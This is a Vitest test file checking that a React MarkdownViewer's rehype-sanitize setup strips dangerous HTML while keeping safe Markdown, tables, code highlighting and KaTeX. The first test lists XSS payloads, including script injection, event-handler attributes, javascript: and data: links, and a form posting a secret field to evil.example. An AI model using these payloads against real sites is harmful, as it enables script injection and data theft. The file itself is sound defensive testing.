import { createElement } from "react";
import { renderToString } from "react-dom/server";
import { beforeAll, describe, expect, it } from "vitest";
import MarkdownViewer, {
  buildMarkdownSanitizeSchema,
  loadMathPlugins,
  loadRehypeExtras,
} from "../src/components/viewers/MarkdownViewer";

const renderMd = (content: string) =>
  renderToString(createElement(MarkdownViewer, { content }));

describe("MarkdownViewer rehype-raw + rehype-sanitize XSS defense", () => {
  beforeAll(async () => {
    await loadRehypeExtras();
    await loadMathPlugins();
  });

  it("blocks iframe srcdoc, script, svg onload, img onerror, javascript/vbscript/data links, meta refresh, and form elements", () => {
    const payloads = [
      '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
      '<iframe src="https://evil.example/phish"></iframe>',
      '<svg onload="alert(1)"><script>alert(2)</script></svg>',
      '<img src="x" onerror="alert(1)" />',
      '<img src="javascript:alert(1)" />',
      '<img src="data:text/html,<script>alert(1)</script>" />',
      "<script>alert(1)</script>",
      '<a href="javascript:alert(1)">js-link</a>',
      '<a href="vbscript:msgbox(1)">vb-link</a>',
      '<a href="data:text/html,<script>alert(1)</script>">data-link</a>',
      "[md-js-link](javascript:alert(1))",
      '<meta http-equiv="refresh" content="0;url=https://evil.example" />',
      '<base href="https://evil.example/" />',
      '<link rel="stylesheet" href="https://evil.example/x.css" />',
      '<style>body { display: none; }</style>',
      '<object data="https://evil.example/x.swf"></object>',
      '<embed src="https://evil.example/x.swf" />',
      '<form action="https://evil.example/steal" method="post"><input type="text" name="secret" /><textarea>t</textarea><select><option>a</option></select><button type="submit">Submit</button></form>',
      '<div data-memento-math="display" onclick="alert(1)">E = mc^2</div>',
    ];

    const html = renderMd(payloads.join("\n\n"));

    expect(html).not.toMatch(/<iframe\b/i);
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toMatch(/<svg\b/i);
    expect(html).not.toMatch(/<object\b/i);
    expect(html).not.toMatch(/<embed\b/i);
    expect(html).not.toMatch(/<style\b/i);
    expect(html).not.toMatch(/<form\b/i);
    expect(html).not.toMatch(/<input\b/i);
    expect(html).not.toMatch(/<textarea\b/i);
    expect(html).not.toMatch(/<select\b/i);
    expect(html).not.toMatch(/<button\b/i);
    expect(html).not.toMatch(/<meta\b/i);
    expect(html).not.toMatch(/<base\b/i);
    expect(html).not.toMatch(/<link\b/i);
    expect(html).not.toMatch(/\bon(?:load|error|click|mouseover|focus)\s*=/i);
    expect(html).not.toMatch(/\bsrcdoc\s*=/i);
    expect(html).not.toMatch(/javascript:/i);
    expect(html).not.toMatch(/vbscript:/i);
    expect(html).not.toMatch(/data:text\/html/i);
    expect(html).not.toContain("alert(1)");
    expect(html).not.toContain("display: none");
    expect(html).not.toContain("data-memento-math");
  });

  it("preserves safe Markdown typography, details/summary, sup/sub/kbd/mark, tables, code highlighting, and KaTeX formulas", () => {
    const md = [
      "## 安全排版验收",
      "",
      "支持 H<sup>2</sup>O、CO<sub>2</sub>、<kbd>Cmd</kbd>+<kbd>K</kbd> 与 <mark>高亮文本</mark>。",
      "",
      "<details open><summary>展开详情</summary>",
      "",
      "内部内容与行内公式 $E = mc^2$。",
      "",
      "</details>",
      "",
      "| 列一 | 公式 |",
      "| --- | --- |",
      "| 积分 | $$\\int_0^1 x^2\\,dx = \\frac{1}{3}$$ |",
      "",
      "$$\\sum_{i=1}^n i = \\frac{n(n+1)}{2}$$",
      "",
      "```python",
      "def greet(name):",
      "    print(name)",
      "```",
    ].join("\n");

    const html = renderMd(md);

    expect(html).toMatch(/<h2[^>]*>安全排版验收<\/h2>/);
    expect(html).toMatch(/<sup[^>]*>2<\/sup>/);
    expect(html).toMatch(/<sub[^>]*>2<\/sub>/);
    expect(html).toMatch(/<kbd[^>]*>Cmd<\/kbd>/);
    expect(html).toMatch(/<mark[^>]*>高亮文本<\/mark>/);
    expect(html).toMatch(/<details[^>]*>/);
    expect(html).toMatch(/<summary[^>]*>展开详情<\/summary>/);
    expect(html).toContain("<table");
    expect(html).toContain("hljs-keyword");
    expect(html).toContain("hljs-built_in");
    expect(html).toContain('class="katex"');
    expect(html).toContain("katex-display");
    expect(html).not.toContain("katex-error");
  });

  it("exports a strict sanitize schema excluding dangerous tags and protocols", async () => {
    const { defaultSchema } = await import("rehype-sanitize");
    const schema = buildMarkdownSanitizeSchema(defaultSchema);
    const tags = new Set(schema.tagNames ?? []);

    for (const forbidden of [
      "iframe",
      "script",
      "object",
      "embed",
      "style",
      "form",
      "input",
      "textarea",
      "select",
      "button",
      "meta",
      "base",
      "link",
      "svg",
    ]) {
      expect(tags.has(forbidden), `tag ${forbidden} must be disallowed`).toBe(false);
    }
    for (const allowed of ["details", "summary", "sup", "sub", "kbd", "table", "mark"]) {
      expect(tags.has(allowed), `tag ${allowed} must be allowed`).toBe(true);
    }
    expect(schema.protocols?.href).toEqual(["http", "https", "mailto"]);
    expect(schema.protocols?.src).toEqual(["http", "https"]);
  });
});
